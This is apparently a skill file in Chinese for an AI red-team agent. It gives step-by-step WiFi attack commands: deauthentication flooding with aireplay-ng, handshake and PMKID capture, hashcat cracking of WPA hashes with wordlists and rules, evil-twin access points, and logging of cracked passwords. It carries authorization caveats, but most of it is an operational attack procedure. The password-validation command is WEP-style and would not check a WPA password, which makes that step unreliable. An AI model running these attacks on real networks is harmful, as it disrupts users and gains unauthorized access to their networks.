---
name: wireless-wifi
description: WiFi 攻击面：握手包抓取、PMKID、WPA 破解、aircrack-ng 全流程与无线侦察
whenToUse: 目标场景有无线网络：抓握手包、破解 WPA/WPA2、无线侦察或 AP 仿冒测试
role: recon
enabled: true
---

# WiFi 无线攻击（握手抓取 / WPA 破解）

无线攻击的完整链路：**抓包 → 破解 → 验证**。前提是无线网卡支持监听模式
（`airmon-ng` 能列出监听接口），**无监听网卡的主机走 VPS 或专用硬件**。

## 一、环境准备

```bash
# 1) 检查无线网卡与监听能力
iw dev                     # 看无线接口
airmon-ng                  # 列出可监听的接口（wlan0mon 等）
# 监听模式需要驱动支持；proot 容器里一般没有无线网卡，用宿主机或 VPS 执行

# 2) 工具清单（Kali 自带）
which aircrack-ng airodump-ng aireplay-ng hcxdumptool hcxpcapngtool
```

**网络限制**：容器/proot 环境无无线网卡，以下命令在**有网卡的机器**（Kali/靶场主机）执行。

## 二、握手包抓取

```bash
# 1) 开启监听 + 扫描周围网络
airmon-ng start wlan0
airodump-ng wlan0mon                      # 扫描周边 AP，记录 BSSID/信道/加密方式

# 2) 锁定目标 AP，抓握手包
airodump-ng -c <信道> --bssid <BSSID> -w runs/target wlan0mon

# 3) 触发握手：用 aireplay-ng 打 deauth（需要客户端在线）
aireplay-ng --deauth 10 -a <BSSID> wlan0mon
# 若没有客户端：等目标关联，或用 PMKID 方式直接抓（无需客户端）

# 4) 确认抓到握手
airodump-ng 的窗口里会显示抓包状态，握手包存在 runs/target-01.cap
# 验证：aircrack-ng runs/target-01.cap  能列出抓到的客户端即成功
```

## 三、PMKID 抓取（无客户端场景）

```bash
# hcxdumptool：直接向 AP 请求 PMKID，无需任何客户端在线
hcxdumptool --iface wlan0mon --enable_status 15 \
  --target_bssid <BSSID> --rcv_clientmac=1 --active_beacon=1 \
  -w runs/pmkid

# 抓完转 pcapng，交给 hcxpcapngtool 提取哈希
hcxpcapngtool -o runs/pmkid.hcx runs/pmkid.pcapng
```

## 四、WPA 破解

```bash
# 1) 哈希提取（握手包或 PMKID 统一转 hash）
hcxpcapngtool -o runs/hash.hcx runs/target-01.cap

# 2) 离线破解：hashcat（无 GPU 走 CPU 模式，速度低两个量级，耐心等）
#    WPA-PBKDF2-PMKID+EAPOL 格式 22000
hashcat -m 22000 runs/hash.hcx WORDLIST --force -D 1
#    用高频字典优先（rockyou.txt），不够再上规则（-r rules）
hashcat -m 22000 runs/hash.hcx runs/rockyou.txt -r rules/best64.rule --force -D 1

# 3) 验证：用破解出的口令尝试关联（在目标 AP 上关联成功即确认）
iwconfig wlan0mon essid <SSID> && sudo iwconfig wlan0mon key <pass>
# 注意：验证关联要在测试环境做，避免影响真实网络
```

**破解成本预期**：CPU 模式 8 位纯数字约数分钟，复杂口令可能需要数天。
先用高频字典跑，不盲目开暴力。

## 五、无线侦察与 AP 仿冒（进阶）

```bash
# 1) 无线侦察：扫描周边所有 AP 与客户端，绘制无线环境地图
airodump-ng wlan0mon            # 长开扫描，记录 BSSID/信道/加密/客户端
# 结果可与 osint-footprint 的资产表交叉，识别目标内网无线段

# 2) 恶意双开（evil twin）要点（实验环境）：
#    - 同信道、同 SSID 仿冒目标 AP
#    - 用 hostapd-mana 或 airgeddon 搭建
#    - 客户端自动关联后抓握手/凭证
#    必须在授权测试环境使用，不碰真实用户网络

# 3) 蓝牙侧（BLE）：btlejack 做 BLE 嗅探（需要特定硬件，实战少用）
```

## 六、验证与落库

- 握手包/PMKID 抓到：落 `redteam_finding`（category=`wifi-handshake`），
  附 BSSID、SSID、加密方式、抓包文件路径（不落哈希明文）。
- 破解成功：落 `redteam_credential`（source=`wifi-crack`），**口令脱敏**（只记前 2 位 + 后 2 位）。
- **抓取的握手包不外发**：属于敏感证据，本地保留，报告只引用。
- 所有无线操作在授权环境执行，不干扰真实网络用户。

## 参考

- aircrack-ng 官方：<https://www.aircrack-ng.org/>
- hcxtools（PMKID）：<https://github.com/reaper-x/hcxtools>
- hashcat：<https://hashcat.net/hashcat/>
- 无线攻击编排：<https://github.com/airgeddon/airgeddon>
